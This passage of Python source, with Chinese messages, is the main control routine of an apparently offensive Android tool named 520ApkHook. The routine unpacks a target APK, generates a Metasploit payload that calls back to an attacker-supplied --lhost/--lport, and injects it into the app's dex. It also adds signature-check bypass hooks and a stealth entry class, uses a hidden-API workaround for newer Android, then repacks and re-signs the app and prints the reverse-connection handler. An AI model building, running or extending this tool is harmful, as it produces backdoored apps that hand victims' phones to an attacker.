        except OSError as exc:
            Print.PrintError(f'写入 report.json 失败: {exc}')
        return path

    # ------------------------------------------------------------------ 主控
    def Run(self):
        Print.PrintLogo(LOGO)
        Print.PrintRule(f'520ApkHook {VERSION} / {CODENAME}')
        Print.PrintInfo(f'    original by {AUTHOR}; v2.x maintained by {MAINTAINER}')
        help_ = MODE_HELP.get(self.Args.mode, {})
        Print.PrintInfo(f'    mode {self.Args.mode}: {MODES.get(self.Args.mode, "?")}'
                        f'  |  jobs={self.Jobs}')
        if help_:
            Print.PrintInfo(f"    做什么: {help_['do']}")
            Print.PrintInfo(f"    适用机型: {help_['works_on']}"
                            f"  |  需要 --lhost/--lport: "
                            f"{'是' if help_['needs_lport'] else '否'}"
                            f"  |  加密 payload: {'是' if help_['encrypt_payload'] else '否'}")

        if getattr(self.Args, 'analyze', False):
            try:
                self.Step('环境检查', self.CheckEnvironment)
                report = self.Step('APK 体检', self.Analyze)
            except (ToolError, InjectError, ManifestError) as exc:
                self.Fail('体检中断', exc)
                return 1
            self.WriteReport()
            return 0 if report.get('ok') else 2

        if self.WantPayload and not (self.Args.lhost and self.Args.lport):
            self.Fail(f'模式 {self.Args.mode} 需要 --lhost 和 --lport')

        if self.WantShell:
            ladder = features.hiddenapi.ShellLadder(self.HiddenApi)
            if not ladder and self.EncryptDex:
                # 只有「壳要自己把解密后的宿主 dex 塞回 ClassLoader」才依赖隐藏 API；
                # 3.0 默认明文宿主 dex（ART 自己加载），关掉豁免也能跑。
                self.Fail('模式 %d 开了 --encrypt-dex，壳需要隐藏 API'
                          '（DexPathList.makePathElements）把解密后的宿主 dex 塞回'
                          ' ClassLoader，而你用 --hiddenapi off 关掉了绕过；在 Android 10+ '
                          '会加载失败。改用 --hiddenapi auto，去掉 --encrypt-dex，'
                          '或换 -m 6（零改 dex + 内存加载）' % self.Args.mode)
            if ladder:
                Print.PrintInfo(
                    f'    隐藏 API 阶梯: {" -> ".join(ladder)}'
                    '（Android 10+ 靠 Unsafe 豁免 / 落地 dex 加载）')
            else:
                Print.PrintInfo('    隐藏 API: 关闭（宿主 dex 明文，不需要豁免）')

        try:
            self.Step('环境检查', self.CheckEnvironment)
            if self.DryRun:
                self.Step('计划预览', self.Plan)
                self.WriteReport()
                Print.PrintRule('dry-run 结束（WorkDir 里只有解包副本，没有生成 APK）')
                return 0
            self.Step('解包 APK', self.Prepare)
            self.Step('模式兼容检查', self.CheckModeCompat)
            if self.ScanSig or self.SigBypass:
                self.Step('扫描签名校验点', self.ScanSignature)
            if self.WantPayload:
                self.Step('生成 payload', self.BuildMsf)
            if self.NeedAppSmali:
                self.Step('反编译 dex', self.Disassemble)
            if self.WantPayload:
                self.Step('注入 payload', self.InjectPayload)
            if self.SigBypass:
                self.Step('生成签名改写', self.BuildSignatureHook)
            if self.Stealth or self.SigBypass:
                self.Step('生成入口类', self.BuildEntry)
            self.Step('改写 AndroidManifest', self.PatchManifest)
            if self.NeedAppSmali or self.ProviderMode or self.WantPayload:
                self.Step('回编译 dex', self.Reassemble)
            self.Step('重排 dex', self.LayoutDex)
            self.Step('处理 so', self.InstallLibs)
            self.Step('打包 APK', self.Pack)
            if self.CertProfile:
                self.Step('准备签名证书', self.PrepareSigning)
            self.Step('签名', self.Sign)
            verify = self.Step('产物自检', self.SelfCheck)
            if self.SplitKind:
                self.Step('输出拆分包', self.EmitSplits)
        except (ToolError, InjectError, ManifestError) as exc:
            self.Fail('流程中断', exc)
            return 1
        except FileNotFoundError as exc:
            self.Fail('缺少文件', exc)
            return 1

        report_path = self.WriteReport()
        Print.PrintRule('完成')
        Print.PrintSuccess(f"产物: {self.Paths['out_apk']}")
        if self.Report.get('payload'):
            Print.PrintInfo(f"handler: {self.Paths['handler']}")
            Print.PrintInfo(f"payload: {self.Report['payload']['payload']} "
                            f"{self.Args.lhost}:{self.Args.lport}")
        Print.PrintInfo(f'报告: {report_path}')
        if self.LogPath:
            Print.PrintInfo(f'日志: {self.LogPath}')
        summary = self.Report.get('verify') or {}
        if summary.get('sha256'):
            Print.PrintInfo(f"SHA256: {summary['sha256']}")
        Print.PrintInfo(f"耗时: {self.Report.get('total_seconds', 0):.1f}s "
                        f"(jobs={self.Jobs})")
        Print.PrintInfo(f'{config.PROJECT_URL}  |  {MAINTAINER}')
        if verify.get('ok'):
            Print.PrintSuccess('自检全部通过，可安装到 Android 5.0 ~ 17')
            return 0
        Print.PrintError('自检存在问题，请看 report.json 的 problems 字段')
        return 2
